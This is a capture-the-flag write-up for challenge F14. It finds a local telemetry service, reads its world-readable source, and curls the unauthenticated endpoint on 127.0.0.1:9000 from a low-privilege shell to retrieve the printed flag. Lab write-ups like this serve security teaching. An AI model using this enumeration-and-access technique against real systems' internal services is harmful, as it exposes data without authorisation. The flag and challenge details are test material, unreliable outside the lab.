# F14, internal telemetry endpoint

Flag: `FLAG{b4sh_h1st0ry_1s_4_d14ry}`

**Step 1.** List services:

```bash
systemctl cat hal9042-telemetry.service
```

**What we find.**

```
User=nobody
Environment=F14_PORT=9000
Environment=F14_PATH=/internal/telemetry
EnvironmentFile=/etc/hal9042/telemetry.env
ExecStart=/usr/bin/python3 /opt/hal9042/services/telemetry.py
```

**Step 2.** The Python source is world readable:

```bash
grep -A3 do_GET /opt/hal9042/services/telemetry.py
```

The handler serves the flag straight back on the configured path, no
authentication of any kind. The loopback bind is treated as trust
boundary, but every local shell already sits inside it.

**Step 3.** From any local shell (`www-data` is enough):

```bash
curl -s http://127.0.0.1:9000/internal/telemetry
# FLAG{b4sh_h1st0ry_1s_4_d14ry}
```
